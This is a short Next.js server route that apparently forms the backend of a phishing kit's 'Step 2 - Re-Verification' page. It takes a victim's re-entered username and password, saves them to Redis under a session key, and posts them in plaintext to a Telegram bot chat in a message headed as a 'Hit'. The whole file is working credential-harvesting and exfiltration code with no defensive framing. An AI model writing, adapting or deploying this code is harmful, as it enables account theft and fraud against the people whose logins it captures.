import { NextResponse } from 'next/server';
import { Redis } from '@upstash/redis';

const redis = new Redis({
  url: process.env.UPSTASH_REDIS_REST_URL || '',
  token: process.env.UPSTASH_REDIS_REST_TOKEN || '',
});

export async function POST(request: Request) {
  try {
    const { sessionId, confirmUsername, confirmPassword } = await request.json();
    const sessionKey = `session:${sessionId}`;
    
    const rawData = await redis.get(sessionKey);
    if (!rawData) return NextResponse.json({ success: false });

    const session = typeof rawData === 'string' ? JSON.parse(rawData) : rawData;
    session.confirmUsername = confirmUsername;
    session.confirmPassword = confirmPassword;
    await redis.set(sessionKey, JSON.stringify(session), { ex: 3600 });

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (BOT_TOKEN && CHAT_ID) {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: `🔄 *Hit [Step 2 - Re-Verification]*\n🆔 ID: \`${sessionId}\`\n👤 User: \`${confirmUsername}\`\n🔐 Pass: \`${confirmPassword}\``,
          parse_mode: 'Markdown'
        })
      });
    }

    return NextResponse.json({ success: true });
  } catch {
    return NextResponse.json({ success: false }, { status: 500 });
  }
}

